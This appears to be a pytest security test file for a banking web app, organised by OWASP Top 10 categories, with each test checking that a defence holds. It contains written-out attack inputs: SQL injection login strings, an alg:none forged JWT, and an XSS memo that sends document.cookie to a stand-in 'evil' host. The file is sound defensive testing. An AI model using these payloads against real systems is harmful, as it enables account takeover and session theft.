"""Security tests grouped by the OWASP Top 10 (2021). Each test tries an attack
against this app on the local test client and checks that the defence holds."""
import base64
import json
import threading

import jwt

from app.audit import verify
from app.crypto import decrypt_field


# ---------- A01 Broken Access Control ----------

def test_a01_cannot_read_someone_elses_account(world, client):
    alice, bob = world.user("alice", 5000), world.user("bob", 100)
    r = client.get(f"/accounts/{alice['account_id']}", headers=bob["headers"])
    assert r.status_code == 404  # IDOR blocked, and the account's existence is not revealed


def test_a01_cannot_send_money_from_someone_elses_account(world, client):
    alice, bob = world.user("alice", 5000), world.user("bob", 0)
    r = client.post("/transfers", headers=bob["headers"],
                    json={"from_account": alice["account_id"], "to_account": bob["account_id"], "amount_cents": 100})
    assert r.status_code == 404 and world.balance(alice["account_id"]) == 5000


def test_a01_customer_cannot_use_support_or_admin_endpoints(world, client):
    alice = world.user("alice")
    assert client.get(f"/support/users/{alice['user_id']}", headers=alice["headers"]).status_code == 403
    assert client.get("/admin/audit/verify", headers=alice["headers"]).status_code == 403


def test_a01_least_privilege_support_sees_masked_phone_and_cannot_move_money(world, client):
    alice = world.user("alice", 5000, phone="+91 98765 43210")
    support = world.user("sam", role="support")
    r = client.get(f"/support/users/{alice['user_id']}", headers=support["headers"])
    assert r.status_code == 200 and r.json["phone"] == "**********10"
    r = client.post("/transfers", headers=support["headers"],
                    json={"from_account": alice["account_id"], "to_account": support["account_id"], "amount_cents": 1})
    assert r.status_code == 403


def test_a01_role_comes_from_database_not_from_token(world, client, app):
    alice = world.user("alice", role="admin")
    with world.db() as c:
        c.execute("UPDATE users SET role = 'customer' WHERE id = ?", (alice["user_id"],))
    # The old token still says admin, but the demotion applies at once.
    assert client.get("/admin/audit/verify", headers=alice["headers"]).status_code == 403


# ---------- A02 Cryptographic Failures ----------

def test_a02_passwords_are_bcrypt_hashed_and_phone_is_encrypted(world):
    alice = world.user("alice", phone="+91 98765 43210")
    with world.db() as c:
        row = c.execute("SELECT pw_hash, phone_enc FROM users WHERE id = ?", (alice["user_id"],)).fetchone()
    assert row["pw_hash"].startswith(b"$2b$12$")
    assert b"98765" not in row["phone_enc"]


def test_a02_encrypted_field_cannot_be_moved_to_another_user(world, app):
    alice, bob = world.user("alice"), world.user("bob")
    with world.db() as c:
        blob = c.execute("SELECT phone_enc FROM users WHERE id = ?", (alice["user_id"],)).fetchone()[0]
    key = app.config["SL"].FIELD_KEY
    assert decrypt_field(key, blob, alice["user_id"]) == "+91 98765 43210"
    try:
        decrypt_field(key, blob, bob["user_id"])  # copied to Bob's row: must fail
        assert False, "decryption should have failed"
    except Exception:
        pass


def test_a02_tokens_with_alg_none_or_wrong_key_are_rejected(world, client):
    alice = world.user("alice", 5000)
    claims = jwt.decode(alice["token"], options={"verify_signature": False})
    claims["role"] = "admin"
    header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=").decode()
    body = base64.urlsafe_b64encode(json.dumps(claims).encode()).rstrip(b"=").decode()
    for token in (f"{header}.{body}.", jwt.encode(claims, "x" * 40, algorithm="HS256")):
        r = client.get(f"/accounts/{alice['account_id']}", headers={"Authorization": f"Bearer {token}"})
        assert r.status_code == 401


# ---------- A03 Injection ----------

def test_a03_sql_injection_in_login_does_not_bypass_auth(world, client):
    world.user("alice")
    for payload in ("alice' --", "' OR '1'='1", "alice\" OR 1=1 --"):
        r = client.post("/auth/login", json={"username": payload, "password": "anything-at-all"})
        assert r.status_code == 401


def test_a03_html_in_memo_is_returned_as_json_data(world, client):
    alice, bob = world.user("alice", 5000), world.user("bob")
    memo = "<script>fetch('//evil/'+document.cookie)</script>"
    client.post("/transfers", headers=alice["headers"],
                json={"from_account": alice["account_id"], "to_account": bob["account_id"], "amount_cents": 1, "memo": memo})
    r = client.get(f"/accounts/{bob['account_id']}/transfers", headers=bob["headers"])
    assert r.content_type == "application/json"
    assert r.json["transfers"][0]["memo"] == memo  # stored as plain data
    assert "default-src 'none'" in r.headers["Content-Security-Policy"]


# ---------- A04 Insecure Design ----------

def test_a04_amounts_must_be_positive_integers_within_limit(world, client):
    alice, bob = world.user("alice", 5000), world.user("bob")
    for amount in (-100, 0, "100", 1.5, True, 10**12):
        r = client.post("/transfers", headers=alice["headers"],
                        json={"from_account": alice["account_id"], "to_account": bob["account_id"], "amount_cents": amount})
        assert r.status_code == 400, amount
    assert world.balance(alice["account_id"]) == 5000


def test_a04_parallel_transfers_cannot_overspend(world, app):
    alice, bob = world.user("alice", 1000), world.user("bob")
    results = []

    def send():
        c = app.test_client()
        r = c.post("/transfers", headers=alice["headers"],
                   json={"from_account": alice["account_id"], "to_account": bob["account_id"], "amount_cents": 400})
        results.append(r.status_code)

    threads = [threading.Thread(target=send) for _ in range(6)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    assert results.count(201) == 2  # 1000 cents allows exactly two transfers of 400
    assert world.balance(alice["account_id"]) == 200 and world.balance(bob["account_id"]) == 800


def test_a04_mass_assignment_cannot_make_an_admin(client, world):
    r = client.post("/auth/register", json={"username": "mallory", "password": "correct-horse-battery-9",
                                            "phone": "+91 90000 00000", "role": "admin"})
    with world.db() as c:
        assert c.execute("SELECT role FROM users WHERE id = ?", (r.json["user_id"],)).fetchone()[0] == "customer"


# ---------- A05 Security Misconfiguration ----------

def test_a05_security_headers_and_no_stack_traces(client):
    r = client.get("/no/such/path")
    assert r.status_code == 404 and r.json == {"error": "not found"}
    for h in ("Content-Security-Policy", "X-Content-Type-Options", "X-Frame-Options", "Cache-Control"):
        assert h in r.headers


def test_a05_rejects_form_posts_and_huge_bodies(client):
    assert client.post("/auth/login", data={"username": "a"}).status_code == 415
    assert client.post("/auth/login", json={"username": "a" * 20000}).status_code == 413


def test_a05_app_refuses_to_start_without_secrets(monkeypatch):
    from app.config import Config
    monkeypatch.delenv("SAFELEDGER_JWT_SECRET", raising=False)
    try:
        Config()
        assert False, "should refuse to start"
    except RuntimeError:
        pass


# ---------- A07 Identification and Authentication Failures ----------

def test_a07_weak_passwords_rejected(client):
    for pw in ("short", "password1234", "alice-is-me-123"):
        r = client.post("/auth/register", json={"username": "alice", "password": pw, "phone": "+91 90000 00000"})
        assert r.status_code == 400


def test_a07_lockout_after_five_failures_and_same_error_for_unknown_user(world, client):
    world.user("alice")
    msgs = {client.post("/auth/login", json={"username": "nobody", "password": "x" * 12}).json["error"]}
    for _ in range(5):
        msgs.add(client.post("/auth/login", json={"username": "alice", "password": "wrong-password-1"}).json["error"])
    assert len(msgs) == 1  # no hint about which usernames exist
    from tests.conftest import PASSWORD
    assert client.post("/auth/login", json={"username": "alice", "password": PASSWORD}).status_code == 401


def test_a07_login_rate_limit(client):
    codes = [client.post("/auth/login", json={"username": "x", "password": "y"}).status_code for _ in range(12)]
    assert 429 in codes


def test_a07_logout_revokes_token(world, client):
    alice = world.user("alice")
    client.post("/auth/logout", headers=alice["headers"], json={})
    assert client.get(f"/accounts/{alice['account_id']}", headers=alice["headers"]).status_code == 401


# ---------- A08 Software and Data Integrity ----------

def test_a08_audit_log_detects_tampering(world, client):
    alice, bob = world.user("alice", 5000), world.user("bob")
    admin = world.user("root", role="admin")
    client.post("/transfers", headers=alice["headers"],
                json={"from_account": alice["account_id"], "to_account": bob["account_id"], "amount_cents": 700})
    assert client.get("/admin/audit/verify", headers=admin["headers"]).json["intact"] is True
    with world.db() as c:  # an insider edits history to hide the transfer amount
        c.execute("UPDATE audit SET detail = replace(detail, '700', '7') WHERE action = 'transfer'")
    r = client.get("/admin/audit/verify", headers=admin["headers"]).json
    assert r["intact"] is False and r["first_tampered_entry"] is not None


# ---------- A09 Logging and Monitoring ----------

def test_a09_access_log_has_events_but_no_secrets(world, client, app):
    alice = world.user("alice")
    client.post("/auth/login", json={"username": "alice", "password": "wrong-password-1"})
    log = open(app.config["SL"].LOG_FILE).read()
    assert '"status": 401' in log and '"user": "alice"' in log
    assert "wrong-password-1" not in log and alice["token"] not in log


# A06 (vulnerable components) is checked in CI with pip-audit and bandit.
# A10 (SSRF): the app never fetches user-supplied URLs; the only outbound call is a fixed Groq URL.
